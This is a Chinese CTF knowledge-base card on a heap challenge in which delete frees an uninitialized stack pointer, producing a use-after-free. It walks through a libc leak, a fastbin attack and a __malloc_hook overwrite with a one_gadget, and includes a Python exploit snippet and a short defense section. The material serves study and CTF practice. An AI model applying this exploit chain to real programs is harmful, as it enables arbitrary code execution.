---
id: ctf-pwn-heap-delete-uninitialized-local-pointer-free-uaf-fastbin-malloc-hook
title: 菜单堆题 delete 用栈上未初始化的局部指针 free：先 view 目标 chunk 让其指针留在栈上，再以不存在的标题触发 free 残留指针 → UAF → fastbin attack 打 __malloc_hook
type: scenario
domain: ctf
path: ctf/pwn
technique: heap-delete-uninitialized-local-pointer-free-stack-residue-uaf
tags:
- ctf
- pwn
- heap
- uaf
- uninitialized-variable
- fastbin-attack
- malloc-hook
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1459
  verified_at: '2026-12-21T06:36:45+08:00'
  notes: 已对照原文核对：delete 查找未命中（i=31）仍 free 栈上未初始化局部变量、先 show 把目标 chunk 指针留在栈上、unsorted 泄露（base=libc-0x3C4B78）、fastbin attack 打 malloc_hook 写入 one_gadget 的 exp 与原文一致；卡内无比赛名/题名/flag/赛事域名；domain=ctf 与 path 首段一致。dedup 最近邻为不同形态（delete 不清表指针等），非同链。
url: /docs/ctf/pwn/ctf-pwn-heap-delete-uninitialized-local-pointer-free-uaf-fastbin-malloc-hook/
draft: false
kb_aliases:
- delete 未初始化变量 free
- 栈残留指针 free 菜单堆
- view 后 delete 不存在标题 UAF
- delete uninitialized pointer UAF
- 未初始化局部指针 fastbin attack
---

## 一句话结论

笔记类菜单堆题里，`delete(title)` 用一个未初始化的局部指针变量去 free；先 `show/view` 某个 note，它的堆指针会残留在栈上同一位置，随后用不存在的 title 调 `delete`，查找循环走到末尾（原文 i=31）后仍执行 `free(栈上残留的指针)` → 对仍被管理表引用的 chunk 造成 UAF/任意 free。之后走 glibc 2.23 常规套路：unsorted bin 泄露 libc → fastbin attack → 覆写 `__malloc_hook` 为 one_gadget 拿 shell。

## 原理

- delete 函数找 title 的循环未命中时，循环变量走到边界（原文为 31），代码没有 return，继续执行 `free()`；free 的参数是栈上的局部变量（未初始化）。
- x86-64 栈帧复用：前一次 `show/view` 函数的栈帧里同一位置存过某个 note 的堆指针，函数返回后栈内容并未清零，delete 的未初始化局部变量读到的正是这段残留 → free 了那个还在管理表里的 chunk → UAF（管理表仍持有该指针，可继续 show/edit）。
- 原利用链：
  1. `show('1')` 让 note1 的堆指针留在栈上；`delete` 不存在的标题 → free 了 chunk 1。
  2. 再用 show 读已释放 chunk（0xa0 进 unsorted bin），`u64(p.recv(6))` 泄漏 main_arena 指针，`base = libc - 0x3C4B78`。
  3. `add 0x68` 两个块（4、5）进 fastbin；`show('4')` + `delete` 不存在标题 → 释放 chunk 4（又是栈残留指针）。
  4. `edit` 不存在标题写 `p64(malloc_hook-0x23)` 进刚释放块的 fd。
  5. 两次 `add 0x68`：第二次拿到 `malloc_hook-0x23`，写入 `p64(one_gadget)` 与后续字节；再触发一次 malloc 变 shell。
- 边界：依赖题目实现的栈布局（残留指针位于 delete 未初始化变量读取的位置）与 glibc 2.23（无 tcache）。

## 触发条件

- 菜单堆题有 `add/show/edit/delete`，delete 存在未初始化局部指针且未命中即 free 的缺陷。
- 能在 delete 之前调用 show/view 并向栈上“写入”目标 chunk 指针。
- UAF 后有可读接口（泄露）与可写接口（改 fd）。

## 利用步骤

1. add 两个 0xa0 的 note；`show('1')`；`delete('不存在的标题')` → chunk 1 被 free 仍在表里。
2. `show('\n')`（原文用换行作空标题）读残留 → 泄漏 libc。
3. add(0xa0) 占位、add(0x68)（4）、add(0x68)（5）；`show('4')`；`delete('a\n')` → free chunk 4。
4. `edit('\n', p64(malloc_hook-0x23)+'\n')` 改 fastbin fd。
5. add(0x68)×2 → 第二次分配落在 `__malloc_hook-0x23`，写入 one_gadget（如 `base+0x4526a`）。
6. 触发 malloc 执行 one_gadget。

## PoC

原文 exp 核心：

```python
add('1\n',0xa0,'a\n')
add('2\n',0xa0,'b\n')
show('1\n')
delete('a\n')
show('\n')

libc=u64(p.recv(6)+'\x00\x00')
base=libc-0x3C4B78
malloc_hook=base+e.symbols['__malloc_hook']

add('3\n',0xa0,'c\n')
add('4\n',0x68,'d\n')
add('5\n',0x68,'e\n')

show('4\n')
delete('a\n')
edit('\n',p64(malloc_hook-0x23)+'\n')
add('6\n',0x68,'f\n')
add('7\n',0x68,'a'*3+p64(base+0x4526a)*2+p64(base+0x846D0)+'\n')
```

（原文菜单函数的参数以 `\n` 结尾；`delete('a\n')` 即“不存在的标题”。）

## 变体与关联

- glibc 2.23 菜单 UAF 其它形态：[[binary-pwn-heap-glibc223-menu-uaf-unsorted-leak-fastbin-fd-poison-malloc-hook-onegadget]]（delete 不清 table 指针）、[[binary-pwn-heap-uaf-unsorted-bin-libc-leak]]。
- fastbin attack 目标：[[binary-pwn-heap-tcache-poisoning-fd-edit-freehook]]（tcache 版本）。
- 同利用链其它经典堆题：[[binary-pwn-heap-key-realloc-offbyone-overlap-fastbin-realloc-hook-system]]。

## 检测与防御

- 局部变量初始化；查找未命中立即 return，绝不能越界索引后继续用未初始化变量。
- 释放后清空管理表引用；现代编译器可开 `-ftrivial-auto-var-init=zero` 降低栈残留影响。
- 堆题环境可开 tcache/新版 glibc；审计所有 free 路径的参数来源。
